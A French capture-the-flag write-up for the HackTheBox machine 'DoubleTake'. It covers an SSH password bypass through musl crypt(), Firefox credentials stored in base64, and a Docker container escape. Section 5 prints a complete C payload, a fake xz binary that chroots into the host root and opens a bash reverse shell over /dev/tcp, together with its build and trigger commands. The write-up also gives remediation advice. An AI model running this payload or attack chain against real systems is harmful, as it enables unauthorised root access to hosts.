# DoubleTake — HackTheBox

| | |
|---|---|
| **Plateforme** | HackTheBox |
| **OS** | Linux (hôte Ubuntu) + conteneur Docker Alpine |
| **Difficulté** | 🟢 Easy |
| **Date** | 2026-12-15 |
| **Vecteur** | SSH `alpine` (bypass auth musl `crypt()`) → creds Firefox → SSH `bob` → upload d'archive via Zentara `/deploy` → évasion Docker (`docker cp` + faux `xz`) → root hôte |
| **CVE** | CVE-2026-123158 (bypass mot de passe SSH, compte `alpine`) · CVE-2026-41567 (Docker Engine < 29.5.1, décompresseur pris dans le conteneur) |
| **Tags** | ssh · musl · firefox logins.json · base64 · docker · container escape · docker cp · flask |

> Remplacer `<IP>` par l'IP de ta session (change à chaque reset). Dans les sorties ci-dessous, la cible était `10.129.1.183`.

---

## TL;DR

Seuls SSH et un HTTP en Basic auth (realm `Zentara`) sont exposés. Le compte `alpine` a un mot de passe verrouillé, mais un mot de passe très long fait renvoyer `*` au `crypt()` de musl, ce qui correspond à l'entrée verrouillée du shadow (CVE-2026-123158) : on entre en SSH dans un conteneur Alpine. Le profil Firefox du conteneur contient des identifiants simplement encodés en base64 (`encType 0`) : `bob` / `CorrectHorseBatteryStaple`, qui marchent en SSH (user.txt) et sur l'app Zentara. Zentara (Flask, chat avec des agents IA) a une page `/deploy` qui pousse une archive dans le conteneur au chemin choisi ; Docker Engine < 29.5.1 exécute alors le `xz` **du conteneur** côté hôte (CVE-2026-41567) : on remplace `/usr/bin/xz`, puis on envoie un `.tar.xz` pour le déclencher → shell root sur l'hôte.

**nmap (22, 80) → SSH `alpine` via mot de passe long → `logins.json` Firefox → SSH `bob` (user) → `/deploy` : `pwn.tar` (faux xz) puis `pwn_trigger.tar.xz` → root hôte.**

---

## 1. Reconnaissance

```bash
┌──(kali㉿kali)-[~/Documents/hack]
└─$ nmap -sS -sC -sV -p- <IP>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-15 08:19 +0100
Nmap scan report for <IP>
Host is up (0.060s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-auth: 
| HTTP/1.1 401 UNAUTHORIZED\x0D
|_  Basic realm=Zentara
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 157.59 seconds
```

| Port | Service | Version | Piste |
|---|---|---|---|
| 22 | SSH | OpenSSH 10.6 | Vulnérabilité OpenSSH : CVE-2026-123158, bypass de l'auth par mot de passe pour `alpine` |
| 80 | HTTP | nginx 1.24.0 (Ubuntu) | Basic auth, realm `Zentara` → il faut des identifiants |

> Sans creds, le web est bloqué : la surface la plus prometteuse est SSH.

---

## 2. Accès initial — SSH `alpine` (CVE-2026-123158)

**Vecteur :** bypass d'authentification par mot de passe.

**Mécanisme :** le compte `alpine` a un mot de passe verrouillé (`*` dans `/etc/shadow`). Avec un mot de passe très long (~300 octets), le `crypt()` de musl échoue et renvoie `*`, qui est comparé à l'entrée du shadow… et correspond. Le mot de passe « verrouillé » devient donc n'importe quel mot de passe assez long.

Test : connexion avec l'utilisateur `alpine` et un mot de passe très long.

```bash
┌──(kali㉿kali)-[~/Documents/hack]
└─$ ssh alpine@10.129.1.183     
The authenticity of host '10.129.1.183 (10.129.1.183)' can't be established.
ED25519 key fingerprint is: SHA256:u2EVHZXSTdAQE5JLXm4b4V9tOPC/AcVad5rvjvfDHNc
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.1.183' (ED25519) to the list of known hosts.
alpine@10.129.1.183's password: 
Permission denied, please try again.
alpine@10.129.1.183's password: 
Permission denied, please try again.
alpine@10.129.1.183's password: 
Welcome to Alpine!

The Alpine Wiki contains a large amount of how-to guides and general
information about administrating Alpine systems.
See <https://wiki.alpinelinux.org/>.

You can setup the system with the command: setup-alpine

You may change this message by editing /etc/motd.

7f906e0ee8ec:/home/bob$ id ; whoami ; groups
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
alpine
alpine
```

- **J'atterris en tant que :** `alpine` (⚠️ pas root).
- **Où :** le hostname `7f906e0ee8ec` = ID de conteneur → on est dans un **conteneur Docker Alpine** (qui ne fait tourner que sshd), pas sur l'hôte Ubuntu.

---

## 3. Utilisateur — creds Firefox → `bob`

Énumération du conteneur : un profil Firefox traîne, avec un `logins.json`.

```bash
7f906e0ee8ec:~/.mozilla/firefox/zentara.default$ cat logins.json 
{"nextId":2,"logins":[{"id":1,"hostname":"http://172.17.0.1","httpRealm":"Zentara","formActionOrigin":null,"usernameField":"","passwordField":"","encryptedUsername":"Ym9i","encryptedPassword":"Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==","guid":"{a1b2c3d4-e5f6-7890-abcd-ef1234567890}","encType":0,"timeCreated":1730000000000,"timeLastUsed":1730900000000,"timePasswordChanged":1730000000000,"timesUsed":14}],"potentiallyVulnerablePasswords":[],"dismissedBreachAlertsByLoginGUID":{},"version":3}
```

Points clés :
- `hostname: http://172.17.0.1` = l'hôte Docker vu depuis le conteneur (passerelle `docker0`), `httpRealm: Zentara` = la Basic auth du port 80.
- `encType: 0` → les champs « encrypted » sont en fait juste du **base64**, pas du chiffrement (pas besoin de `key4.db` / firepwd).

```bash
echo Ym9i | base64 -d                                    # bob
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d   # CorrectHorseBatteryStaple
```

Réutilisation des identifiants en SSH :

```bash
┌──(kali㉿kali)-[~/Documents/hack]
└─$ ssh bob@10.129.1.183           
bob@10.129.1.183's password: 
Welcome to Alpine!

The Alpine Wiki contains a large amount of how-to guides and general
information about administrating Alpine systems.
See <https://wiki.alpinelinux.org/>.

You can setup the system with the command: setup-alpine

You may change this message by editing /etc/motd.

7f906e0ee8ec:~$ whoami
bob
```

**Flag user :** `user.txt` dans le home de `bob` (non publié — règle HTB).

Les mêmes creds ouvrent l'application web **Zentara** (port 80, Basic auth).

---

## 4. Énumération post-accès — l'app Zentara

- Zentara : application **Flask** de chat avec des agents IA.
- Page **`/deploy`** : permet d'uploader une archive et de l'extraire dans le conteneur **au chemin de son choix**. Côté hôte, c'est Docker Engine qui fait l'extraction (équivalent `PUT /containers/{id}/archive` / `docker cp -`).

**Piste retenue :** Docker Engine vulnérable à CVE-2026-41567.

---

## 5. Élévation de privilèges — évasion Docker (CVE-2026-41567)

**La faille :** lors de l'extraction d'archives compressées (xz ou gzip) transmises via `PUT /containers/{id}/archive` ou `docker cp -`, les versions vulnérables de Docker Engine (antérieures à 29.5.1) recherchent les binaires de décompression (tels que `/usr/bin/xz`) au sein du système de fichiers du **conteneur**, plutôt que dans celui de l'hôte. Le binaire est donc exécuté par le démon Docker, en root, avec nos fichiers.

**Attaque en deux temps :**
1. Upload d'un `.tar` **non compressé** (donc pas de décompresseur appelé) qui écrase `/usr/bin/xz` du conteneur par notre binaire.
2. Upload d'un `.tar.xz` → Docker cherche `xz` dans le conteneur → exécute notre binaire → shell root sur l'hôte.

### Payload (faux `xz`)

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/mount.h>
int main(int argc, char *argv[]) {


// Montez le processus pour accéder aux informations du processus via /proc, ce qui nous permet de localiser
// le système de fichiers racine de l’hôte, dont nous avons besoin pour nous extraire du système de fichiers du conteneur
mount("proc", "/proc", "proc", 0, NULL);

// /proc/1/root fait référence au système de fichiers racine du PID 1 (le processus init de l'hôte).
// Changer le répertoire racine pour celui-ci nous permet de sortir du système de fichiers du conteneur. 
// et nous donne accès au système de fichiers de l’hôte
chroot("/proc/1/root");

// Changement du répertoire de travail : utilisation du répertoire racine de l'hôte au lieu du répertoire racine du conteneur.
chdir("/");

// notre shell inversé (remplacez l'adresse IP par la vôtre)
execl("/bin/bash", "bash", "-c",
"bash -i >& /dev/tcp/<your_IP>/1234 0>&1", NULL);
return 1;}
```

### Étape 1 — remplacer `/usr/bin/xz`

```bash
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../pwn.tar usr/bin/xz
cd ..
```

- `-static` : le conteneur est Alpine (musl), un binaire lié dynamiquement contre la glibc de Kali n'y tournerait pas.
- Upload de `pwn.tar` via `/deploy`, chemin de destination : la racine `/`.

### Étape 2 — déclencher

```bash
nc -lnvp 1234
echo pwn > trigger && tar cf - trigger | xz > pwn_trigger.tar.xz
```

- Upload de `pwn_trigger.tar.xz` via `/deploy`, à la racine `/`.

**Résultat :** shell **root** sur l'hôte dans le listener `nc`.

**Flag root :** `root.txt` (non publié)

> **Pourquoi ça marche :** l'archive `.xz` force Docker à appeler `xz` ; Docker le prend dans le conteneur (contrôlé par nous) mais l'exécute avec ses privilèges d'hôte. Notre binaire monte `/proc`, `chroot` dans `/proc/1/root` (la racine de l'init de l'hôte) et lance le reverse shell : on sort du conteneur.

---

## 6. Remédiation

- Mettre à jour Docker Engine en ≥ 29.5.1 (CVE-2026-41567).
- Mettre à jour musl / OpenSSH (CVE-2026-123158) ; ne pas laisser de comptes inutiles avec mot de passe verrouillé accessibles en SSH (`AllowUsers`, auth par clé uniquement).
- Ne pas stocker de mots de passe dans Firefox sans chiffrement réel (`encType 0` = base64), et ne pas réutiliser le mot de passe web pour SSH.
- Ne pas exposer une fonction de déploiement d'archive arbitraire vers un conteneur (`/deploy`) : chemin de destination imposé, contrôle du contenu.

---

## 7. Leçons / compétences

- Hostname en hexa de 12 caractères = conteneur Docker → penser **évasion de conteneur**, pas privesc classique.
- `172.17.0.1` = hôte Docker vu depuis le conteneur.
- `logins.json` Firefox : vérifier `encType` — à 0, simple base64.
- Réutilisation de mots de passe : toujours tester les creds trouvés sur tous les services (SSH, web).
- Évasion via un binaire exécuté par le démon Docker : `mount proc` → `chroot /proc/1/root` → shell.
- Compiler en `-static` pour une cible Alpine/musl.
- Attaque en 2 étapes : d'abord poser le binaire (tar non compressé), ensuite déclencher (tar.xz).

---

## Références

- CVE-2026-123158 — bypass d'authentification par mot de passe (musl `crypt()` / compte verrouillé)
- CVE-2026-41567 — Docker Engine < 29.5.1, décompresseur exécuté depuis le système de fichiers du conteneur
